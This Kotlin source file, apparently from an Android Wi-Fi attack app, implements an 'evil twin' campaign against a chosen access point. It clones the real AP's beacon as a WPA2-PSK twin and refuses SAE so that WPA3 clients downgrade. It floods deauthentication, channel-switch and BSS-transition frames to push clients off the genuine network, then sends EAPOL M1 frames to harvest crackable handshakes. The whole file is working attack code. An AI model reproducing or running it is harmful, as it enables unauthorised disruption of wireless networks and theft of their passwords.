package li.power.app.wifitandroid.campaign

import kotlinx.coroutines.*
import kotlinx.coroutines.channels.Channel
import li.power.app.wifitandroid.core.CampaignGating
import li.power.app.wifitandroid.dot11.*
import li.power.app.wifitandroid.model.AccessPoint
import java.security.SecureRandom

data class EvilTwinOptions(
    val puntDeauth: Boolean = true,
    val puntCsa: Boolean = true,
    val puntBtm: Boolean = true,
    val csaChannel: Int? = null,
    val twinChannel: Int? = null,
    val puntPeriodMs: Long = 900L,
    val beaconPeriodMs: Long = 100L,
    val maxRunMs: Long = 45_000L
)

data class PuntModes(val deauth: Boolean, val csa: Boolean, val btm: Boolean)

object EvilTwinPunter {
    const val BURST_SIZE = 16
    const val FRAME_GAP_MS = 2L

    /** Matches wifit3 `default_punt_modes`: CSA only when PMF is required/invalid (robust frames blocked). */
    fun defaultPuntModes(ap: AccessPoint): PuntModes {
        val posture = ap.pmfPosture()
        return if (posture == "required" || posture == "invalid") PuntModes(deauth = false, csa = true, btm = false)
        else PuntModes(deauth = true, csa = true, btm = true)
    }

    /** Matches wifit3 `csa_target_channel`: preferred if different from AP channel, else a decoy in-band. */
    fun csaTargetChannel(apChannel: Int, preferred: Int? = null): Int {
        if (preferred != null && preferred != apChannel) return preferred
        if (apChannel > 14) return if (apChannel == 36) 40 else 36
        return if (apChannel == 1) 6 else 1
    }

    fun csaFrame(realBeacon: ByteArray, apChannel: Int, csaChannel: Int): ByteArray? =
        try { Csa.buildCsaBeacon(realBeacon, csaChannel, apChannel) } catch (_: Exception) { null }

    fun framesFor(
        ap: AccessPoint, opts: EvilTwinOptions, realBeacon: ByteArray,
        clientMacs: List<String>, bssid: ByteArray = strToMac(ap.bssid)
    ): List<ByteArray> {
        val frames = ArrayList<ByteArray>()
        if (opts.puntDeauth) {
            val bc = ByteArray(6) { 0xFF.toByte() }
            frames.add(buildDeauth(bc, bssid, bssid, 7))
        }
        if (opts.puntCsa) {
            val twinChannel = opts.twinChannel ?: ap.channel
            val csaCh = csaTargetChannel(ap.channel, opts.csaChannel ?: twinChannel)
            csaFrame(realBeacon, ap.channel, csaCh)?.let { frames.add(it) }
        }
        if (opts.puntBtm) {
            for (c in clientMacs) {
                frames.add(ApFrames.buildBtmRequest(strToMac(c), bssid, bssid, bssid, opts.twinChannel ?: ap.channel))
            }
        }
        return frames
    }

    fun defaultOptions(ap: AccessPoint, puntPeriodMs: Long = 900L, maxRunMs: Long = 45_000L): EvilTwinOptions {
        val m = defaultPuntModes(ap)
        return EvilTwinOptions(puntDeauth = m.deauth, puntCsa = m.csa, puntBtm = m.btm, puntPeriodMs = puntPeriodMs, maxRunMs = maxRunMs)
    }
}

data class EvilTwinStats(
    var probesWildcard: Int = 0,
    var probesDirect: Int = 0,
    var authCount: Int = 0,
    var assocCount: Int = 0,
    var m2Count: Int = 0,
    val clientPhases: MutableMap<String, String> = HashMap()
)

object EvilTwinCampaign {
    private data class Obs(
        val anonce: ByteArray, var nextReplay: Long = 2, var nextAt: Long = 0, var remaining: Int = 3
    )

    suspend fun run(host: CampaignHost, ap: AccessPoint, options: EvilTwinOptions? = null): Boolean {
        val opts = options ?: EvilTwinPunter.defaultOptions(ap)
        val gate = CampaignGating.evilTwin(ap)
        if (!gate.ok) { host.log("[EvilTwin] ${gate.reason}"); return false }
        val beaconRaw = ap.lastBeaconFrame
        if (beaconRaw == null || beaconRaw.size < 36) { host.log("[EvilTwin] no captured beacon to clone"); return false }
        val ssidBytes = ap.ssidBytes ?: ap.ssid?.toByteArray(Charsets.UTF_8) ?: ByteArray(0)
        if (ssidBytes.isEmpty()) { host.log("[EvilTwin] SSID unknown (hidden)"); return false }
        val bssid = strToMac(ap.bssid)
        val ssid = ssidBytes.toString(Charsets.UTF_8)
        val bss = ApFrames.parseBssConfig(beaconRaw, ap.channel, bssid, ApFrames.ENC_WPA2_PSK, ssidBytes)
        val driver = host.driverOrNull
        val before = Campaigns.crackableCaptureKeys(host.sink.getAp(ap.bssid) ?: ap)
        host.log("[EvilTwin] Cloning ${ap.bssid} \"$ssid\" on CH ${ap.channel} as WPA2-PSK (downgrade)")
        host.acquireChannel(ap.channel)
        var activeMon = false
        val stats = EvilTwinStats()
        val pending = HashMap<String, Obs>()
        val rand = SecureRandom()
        val frames = Channel<Packet>(Channel.UNLIMITED)
        val sub = host.addFrameObserver { frames.trySend(it) }
        val tsfZero = System.nanoTime()
        fun tsf(): Long = (System.nanoTime() - tsfZero) / 1000L

        try {
            if (driver != null) { driver.enableActiveMonitor(bssid, bssid); activeMon = true }
            val modeNames = listOfNotNull(
                "deauth".takeIf { opts.puntDeauth }, "CSA".takeIf { opts.puntCsa }, "BTM".takeIf { opts.puntBtm }
            ).joinToString("+").ifEmpty { "none" }
            val pmfPosture = ap.pmfPosture()
            if (pmfPosture == "required" || pmfPosture == "invalid") {
                host.log("[EvilTwin] PMF ${if (pmfPosture == "required") "required" else "invalid"}: CSA-only punter (no deauth/BTM)")
            }
            host.log("[EvilTwin] beaconing WPA2 twin + punter ($modeNames)")
            val job = host.scope.launch {
                val started = System.currentTimeMillis()
                var lastBeacon = 0L
                var lastPunt = 0L
                var captured = false
                while (!host.stopFlag.get() && isActive) {
                    val now = System.currentTimeMillis()
                    if (now - lastBeacon >= opts.beaconPeriodMs) {
                        host.sendFrame(ApFrames.buildBeacon(bss, tsf()))
                        lastBeacon = now
                    }
                    // Respond to queued client frames
                    while (true) {
                        val pkt = frames.tryReceive().getOrNull() ?: break
                        handleFrame(host, ap, bss, pkt, stats, pending, rand, ssidBytes)
                    }
                    // M1 retransmissions (same ANonce, replay++) as hostapd does
                    val it = pending.entries.iterator()
                    while (it.hasNext()) {
                        val e = it.next()
                        val obs = e.value
                        if (obs.nextAt <= now) {
                            if (obs.remaining <= 0) { it.remove(); continue }
                            val m1 = ApFrames.eapolM1(bssid, strToMac(e.key), obs.anonce, obs.nextReplay)
                            obs.nextReplay += 1; obs.remaining -= 1
                            obs.nextAt = now + if (obs.nextReplay == 3L) 100L else 1000L
                            host.recordInjectedFrame(m1)
                            host.sendFrame(m1)
                        }
                    }
                    // Punt cadence: wifit3 punter bursts (DEAUTH + CSA + per-client BTM, or CSA only under PMF)
                    if ((opts.puntDeauth || opts.puntCsa || opts.puntBtm) && now - lastPunt >= opts.puntPeriodMs) {
                        lastPunt = now
                        val targets = host.sink.clientsForAp(ap.bssid)
                            .filter { it.mac !in host.sink.ownMacs }.map { it.mac }.distinct()
                        val puntFrames = EvilTwinPunter.framesFor(ap, opts, beaconRaw, targets, bssid)
                        outer@ for (frame in puntFrames) {
                            for (i in 0 until EvilTwinPunter.BURST_SIZE) {
                                if (host.stopFlag.get()) break@outer
                                host.sendFrame(frame)
                                delay(EvilTwinPunter.FRAME_GAP_MS)
                            }
                        }
                    }
                    // Capture landed?
                    val curAp = host.sink.getAp(ap.bssid)
                    if (curAp != null && (Campaigns.crackableCaptureKeys(curAp) - before).isNotEmpty()) {
                        host.log("✓ EvilTwin captured crackable handshake from twin (M2=${stats.m2Count}, clients=${stats.clientPhases})")
                        captured = true
                        break
                    }
                    if (now - started > opts.maxRunMs) {
                        host.log("[EvilTwin] timeout after ${opts.maxRunMs / 1000}s (probes=${stats.probesDirect + stats.probesWildcard}, auth=${stats.authCount}, assoc=${stats.assocCount}, m2=${stats.m2Count})")
                        break
                    }
                    delay(25)
                }
                if (!captured && !host.stopFlag.get() && (System.currentTimeMillis() - started) <= opts.maxRunMs) {
                    host.log("[EvilTwin] stopped")
                }
            }
            job.join()
            val curAp = host.sink.getAp(ap.bssid)
            return curAp != null && (Campaigns.crackableCaptureKeys(curAp) - before).isNotEmpty()
        } finally {
            sub.close()
            frames.close()
            if (activeMon) { try { driver?.exitActiveMonitor() } catch (_: Exception) { } }
            host.releaseChannel()
        }
    }

    private fun handleFrame(
        host: CampaignHost, ap: AccessPoint, bss: ApFrames.BssConfig, pkt: Packet,
        stats: EvilTwinStats, pending: MutableMap<String, Obs>, rand: SecureRandom, ssidBytes: ByteArray
    ) {
        val raw = pkt.raw
        if (raw.size < 24) return
        val bssid = bss.bssid
        val addr1 = raw.copyOfRange(4, 10)
        val clientBytes = raw.copyOfRange(10, 16)
        val client = clientBytes.macToStr()
        if (clientBytes.contentEquals(bssid) || isGroupMacBytes(clientBytes)) return
        when (pkt) {
            is ProbeReqPacket -> {
                val reqSsid = pkt.ssidBytes
                if (reqSsid == null || reqSsid.isEmpty()) stats.probesWildcard++
                else if (reqSsid.contentEquals(ssidBytes)) stats.probesDirect++
                else return
                host.sendFrame(ApFrames.buildProbeResponse(bss, clientBytes, (System.nanoTime() / 1000L)))
            }
            is AuthPacket -> {
                if (!addr1.contentEquals(bssid)) return
                stats.authCount++
                pending.remove(client)
                val alg = pkt.algorithm ?: 0
                if (alg == AUTH_SAE) {
                    host.log("[EvilTwin] $client Auth Req (SAE); -> status 13 (SAE unsupported)")
                    host.sendFrame(ApFrames.authResp(bssid, clientBytes, algorithm = AUTH_SAE, status = 13))
                    return
                }
                stats.clientPhases[client] = "AUTHED"
                host.sendFrame(ApFrames.authResp(bssid, clientBytes, algorithm = alg, status = 0))
                host.log("[EvilTwin] $client Auth Req; -> Auth Resp status 0")
            }
            is AssocRequestPacket -> {
                if (!addr1.contentEquals(bssid)) return
                stats.assocCount++
                val reassoc = pkt.type == "reassoc_req"
                val akm = pkt.assocAkm
                if (akm != null && akm in SAE_AKM_SUITES) {
                    host.log("[EvilTwin] $client Assoc Req (SAE AKM); -> status 53 (invalid PMKID)")
                    host.sendFrame(ApFrames.assocResp(bss, clientBytes, status = 53, reassoc = reassoc))
                    return
                }
                pending.remove(client)
                stats.clientPhases[client] = "ASSOCED"
                host.sendFrame(ApFrames.assocResp(bss, clientBytes, status = 0, reassoc = reassoc))
                val anonce = ByteArray(32); rand.nextBytes(anonce)
                val m1 = ApFrames.eapolM1(bssid, clientBytes, anonce, 1L)
                host.recordInjectedFrame(m1)
                pending[client] = Obs(anonce, nextReplay = 2, nextAt = System.currentTimeMillis() + 100)
                host.sendFrame(m1)
                host.log("[EvilTwin] $client Assoc Resp status 0, AID 1; -> M1 (ANonce ${anonce.copyOfRange(0, 4).hex()}…)")
            }
            is EapolPacket -> {
                if (!addr1.contentEquals(bssid)) return
                if (pkt.msgNum == 2) {
                    pending.remove(client)
                    stats.m2Count++
                    stats.clientPhases[client] = "GOT_M2"
                    val n = pkt.nonce ?: ByteArray(0)
                    val n4 = if (n.size >= 4) n.copyOfRange(0, 4) else n
                    host.log("[EvilTwin] <- M2 from $client (SNonce ${n4.hex()}…)")
                }
            }
            else -> {
                // stray data from an unassociated STA: deauth reason 7
                if (pkt.typeId == 2 && pkt.toDs && addr1.contentEquals(bssid) && stats.clientPhases[client] != "ASSOCED" && stats.clientPhases[client] != "GOT_M2") {
                    host.sendFrame(buildDeauth(clientBytes, bssid, bssid, 7))
                }
            }
        }
    }

    fun start(host: CampaignHost, ap: AccessPoint, options: EvilTwinOptions? = null): Job =
        host.scope.launch {
            try { run(host, ap, options) } catch (e: CancellationException) { throw e }
            catch (e: Exception) { host.log("[EvilTwin] error: ${e.message}") }
        }
}
